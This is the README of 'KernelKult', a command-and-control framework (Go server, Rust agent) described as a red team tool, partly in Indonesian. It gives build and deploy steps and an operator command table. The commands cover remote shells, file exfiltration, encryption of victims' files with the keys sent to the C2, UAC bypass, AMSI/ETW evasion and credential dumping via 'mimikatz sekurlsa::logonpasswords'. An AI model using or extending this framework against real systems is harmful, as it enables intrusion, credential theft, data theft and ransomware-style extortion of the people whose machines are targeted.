# KernelKult C2 Framework

**Architecture: Go (C2 Server) + Rust (Agent & Builder)**

A modular red team command-and-control framework designed for stability, stealth, and cross-platform operation.

---

## Project Structure

```text
KernelKult/                     # Project Root
├── c2/                          # C2 Server (Go)
│   ├── cmd/
│   │   └── kernelkult-c2/       #   Entry point (main.go)
│   ├── internal/                #   Private packages
│   │   ├── agent/               #     SQLite management
│   │   ├── server/              #     HTTP handlers
│   │   ├── cli/                 #     Operator CLI
│   │   └── crypto/              #     Crypto utilities
├── agent/                       # Agent (Rust)
│   ├── src/
│   │   ├── main.rs              #   Check-in loop
│   │   ├── config.rs            #   Compile-time config
│   │   ├── comms.rs             #   HTTP protocol
│   │   ├── executor.rs          #   Command execution
│   │   └── crypto.rs            #   AES/RSA hybrid
├── builder/                     # Builder (Rust)
├── dist/                        # Compiled binaries (gitignore)
├── keys/                        # Agent keys (gitignore)
├── offerings/                   # Exfiltrated data (gitignore)
├── scripts/                     # Utility scripts
│   └── build-all.sh             #   One-click build
└── README.md
```

---

## Requirements

- **Go** >= 1.22
- **Rust** >= 1.75
- **SQLite3** headers (`libsqlite3-dev`)
- **Mingw-w64** (for Windows cross-compilation)

---

## Quick Start

### 1. Build Everything
```bash
chmod +x scripts/build-all.sh
./scripts/build-all.sh
```
This will compile the C2 server, Linux agent, and Builder, placing them in `dist/`.

### 2. Run C2 Server
```bash
./dist/kernelkult-c2
```
The console will start in **Main Menu**. Enter `enter c2` to manage agents or `enter build` to configure payloads.

### 3. Build & Deploy
In C2 Mode:
1. Use `start c2` to listen for agents.
2. Configure agent in `builder` mode or use the CLI.
3. Deploy the binary to target.

---

## Security Features

- **RSA-OAEP + SHA256**: Key exchange during registration (C2 holds Private Key).
- **AES-256-GCM**: Symmetric encryption for all communications.
- **Random AES Keys**: Per-file encryption keys reported to C2 for secure file locking.

---

## Stability & Reliability

- **Non-blocking Rituals**: Eksekusi perintah berat (seperti upload, shell commands, pivot, dan exfil) dilakukan pada *background threads* sehingga tidak memblokir sinyal *heartbeat* agen.
- **Anti-Suicide UAC**: Proses elevasi privilese (UAC Bypass) tidak mematikan *instance* agen asli, memastikan keberlanjutan sesi.
- **Resilient Heartbeat**: Pelaporan *heartbeat* secara konstan bahkan ketika agen sedang memproses perintah *shell* interaktif panjang, menghindari pemutusan (*pruning*) prematur oleh C2 Server.
- **Robust Tunneling**: Mendukung tunneling melalui Pinggy, Ngrok, dan Bore dengan pemantauan PID dan *auto-reconnect* (di versi CLI).

---


---

## Modular Toolkit

KernelKult mendukung eksekusi alat pihak ketiga secara on-demand melalui sistem modular.

### 1. Persiapan Modul
Letakkan binary Windows (.exe) yang ingin digunakan ke dalam direktori `c2/modules/` pada server C2.
- `c2/modules/mimikatz.exe`
- `c2/modules/token.exe`
- `c2/modules/bypass.exe`

### 2. Cara Penggunaan
Setelah masuk ke dalam sesi agent (`use agent <id>`), gunakan perintah berikut:

| Perintah | Deskripsi | Contoh |
|----------|-----------|--------|
| `mimikatz <cmd>` | Eksekusi Mimikatz ritual | `mimikatz sekurlsa::logonpasswords` |
| `token <list\|impersonate>` | Token manipulation | `token list` |
| `bypass <amsi\|etw\|all>` | Evasion patching | `bypass amsi` |

Agent akan otomatis mengunduh modul dari C2 jika belum ada di direktori `%TEMP%` target, mengeksekusinya tanpa jendela, dan mengembalikan output secara real-time.

---

## Operator CLI Commands

| Command | Description |
|---------|-------------|
| `check agents` | List connected agents with status |
| `use agent <id>` | Select an agent for interaction |
| `remove agent <id>` | Purge agent data from C2 |
| `shell` | Start interactive shell session |
| `exfil <path>` | Download file from agent |
| `upload <source> <dest>` | Upload file to agent (staged automatically) |
| `encrypt <path>` | Securely lock file with unique AES key |
| `pivot check` | Parallelized subnet discovery (50 threads) |
| `mimikatz <args>` | Execute Mimikatz on target |
| `token <args>` | Execute Token module |
| `bypass <args>` | Execute Bypass module |
| `back` | Return to previous menu |

---

*KernelKult Framework - designed by ash7x*
